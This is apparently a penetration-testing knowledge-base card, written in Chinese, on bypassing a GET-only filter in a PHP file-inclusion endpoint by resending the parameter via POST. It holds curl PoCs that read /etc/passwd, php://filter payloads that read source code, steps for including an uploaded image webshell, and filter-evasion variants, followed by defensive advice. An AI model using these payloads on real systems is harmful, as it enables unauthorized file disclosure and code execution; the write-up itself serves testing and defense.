---
id: web-php-file-inclusion-get-query-blocked-post-param-bypass
title: 文件包含接口 GET 查询串被拦截时改 POST 表单同名参数绕过：过滤只看 GET，include 走 $_REQUEST/$_POST
type: scenario
domain: web
path: web/php/file-inclusion
technique: get-query-filter-post-body-param-bypass
tags:
- web
- php
- file-inclusion
- lfi
- waf-bypass
- parameter-source
- http-method
- post
cve: []
severity: high
confidence: medium
status: verified
created: '2026-12-20'
updated: '2026-12-20'
verification:
  verified_by: verifier-V1423
  verified_at: '2026-12-20T12:32:04+08:00'
  notes: 已对照原文全文与3张图核对：img02 GET files_api.php?file=/etc/passwd 返回 HACKER DETECTED/WRONG INPUT 拦截页，img03 Burp 改 POST form-data file=/etc/passwd 返回 200 OK 及 passwd 全文，img01 为 8011/api 开发中接口列表（web_api/records_api/files_api/database_api），均与卡一致；原文未给源码，「过滤只看 GET、取值走 $_REQUEST/$_POST」为合理推断，卡已标 confidence medium 并用或然表述；POST 读 upload.php 源码与图片马包含为按原文的推断性步骤。未验证点：PoC 未本机复跑。
url: /docs/web/php/file-inclusion/web-php-file-inclusion-get-query-blocked-post-param-bypass/
draft: false
kb_aliases:
- GET 被拦截改 POST 绕过
- 文件包含 GET/POST 参数来源差异
- 过滤只看 $_GET 的 LFI 绕过
- POST 传 file 参数触发文件包含
- HACKER DETECTED 拦截页绕过
- 参数来源不一致绕过
---

## 一句话结论

文件包含接口把 `file=/etc/passwd` 放进 GET 查询串会被拦截页（`HACKER DETECTED / WRONG INPUT`）挡下，但把同名参数挪进 POST 表单 body 后接口正常返回 `/etc/passwd` 内容——拦截逻辑只检查了 GET 查询串（或只对 GET 生效），而实际 include 从 `$_REQUEST['file']`/`$_POST['file']` 取值；GET 被拦时换 POST 传参即可直接打通 LFI，不必再去变形 payload。

## 原理

- PHP 中同一参数有多个来源：`$_GET`、`$_POST`、`$_COOKIE`，`$_REQUEST` 按 `request_order`（常见 `GP`）合并 GET、POST。若拦截代码只对 `$_GET['file']` 做黑名单/正则（如 `preg_match('/etc\/passwd|\.\./', $_GET['file'])` 命中就输出拦截页），而 include/readfile 用的是 `$_REQUEST['file']`、`$_POST['file']` 或 `filter_input(INPUT_POST, ...)`，那么参数改从 POST body 进入后 `$_GET['file']` 为空，检查不触发，取值端照样拿到值。
- 同理，WAF/网关层常见规则只解析请求行 URL 的查询串，对 urlencoded/multipart/JSON 的 body 参数未必解析或解析不全；自研"防护页"也可能只在 GET 分支生效。因此"GET 请求被拦"不等于"端点不可利用"。
- 本例中拦截响应是应用返回的自定义页面（`******** HACKER DETECTED ******** / YOUR IP IS : ... / WRONG INPUT !!`），说明请求已到达业务端，拦截发生在参数检查环节；接口为开发中的 API 目录（同目录列出 `web_api.php`/`records_api.php`/`files_api.php`/`database_api.php`），这类自写接口按"参数名"过滤、取值却用 `$_REQUEST` 的情况很常见。
- 实测：GET `files_api.php?file=/etc/passwd` 被拦；POST form-data `file=/etc/passwd` 返回 200 及 passwd 全文。之后用 POST 传 `php://filter/read=convert.base64-encode/resource=...` 读源码、传上传目录路径包含图片马均成功。

## 触发条件

- 存在用户可控的 include/require/file_get_contents 等包含/读取参数。
- 拦截/黑名单只覆盖 GET 查询串（或只对 GET 方法生效），而取值端接受 POST 参数（`$_REQUEST`、`$_POST`、`php://input`、`filter_input(INPUT_POST, ...)`）。
- 应用未按参数来源统一归一化后再过滤，也未在最终包含点做白名单校验。
- 未启用 `open_basedir` 等兜底限制（否则 LFI 只能读受限范围）。

## 利用步骤

1. 常规 GET 探测，记录拦截表现与参数名：`http://target:8011/api/files_api.php?file=/etc/passwd` → 返回 `HACKER DETECTED / WRONG INPUT` 拦截页。
2. 保持同一 URL 与参数名，改用 POST 传参（`application/x-www-form-urlencoded` 或 `multipart/form-data`）：`file=/etc/passwd` → 返回 200 与 passwd 内容，确认绕过。
3. 继续用 POST 做 LFI：`file=php://filter/read=convert.base64-encode/resource=/var/www/development/uploader/upload.php` 读源码；`file=/var/www/index.html.bak` 等读敏感备份文件。
4. 与文件上传结合：上传图片马后 POST `file=<上传目录>/1.png` 经包含执行 PHP，拿到 webshell。

## PoC

```bash
# 1) GET：被拦截
curl -s 'http://192.168.17.133:8011/api/files_api.php?file=/etc/passwd'
# -> ******** HACKER DETECTED ********  YOUR IP IS : ...  WRONG INPUT !!

# 2) POST 表单同名参数：绕过
curl -s -X POST 'http://192.168.17.133:8011/api/files_api.php' \
  --data-urlencode 'file=/etc/passwd'
# -> root:x:0:0:root:/root:/bin/bash ...
```

Burp 复现：同一请求改为 POST，Body 选 `form-data`，加一行 `file` = `/etc/passwd`，Send 后 `200 OK` 直接返回 passwd 全文。

## 变体与关联

- 参数载体变体：POST urlencoded / multipart / JSON body、Cookie、HTTP 头（若取值端用 `$_REQUEST` 或 `getallheaders()`）、`php://input`；`$_REQUEST` 是否含 POST/Cookie 由 `request_order`/`variables_order` 决定，可逐个来源试。
- 方法/编码变体：GET 被拦时试 POST/PUT 或 GET 带 body；查询串内试分号分隔、双重 URL 编码、`file[]=` 数组等过滤变形。
- 关联：上传图片马后经 LFI 包含执行（[[web-generic-file-upload-image-polyglot-header-check-lfi]]）。
- 反向提示："GET 被拦"≠"无漏洞"：LFI 测试必须覆盖参数的不同来源与 HTTP 方法，否则会漏报。

## 检测与防御

- 在最终包含/读取点做白名单校验（固定允许的文件名/目录前缀），不依赖参数来源；过滤前把多来源参数统一归一化。
- WAF 规则同时覆盖查询串与 body（urlencoded/multipart/JSON），对同名参数跨来源一致检查。
- 配置 `open_basedir`、`allow_url_include=Off`，禁止包含用户可控路径；监控并告警拦截事件后的重复试探。
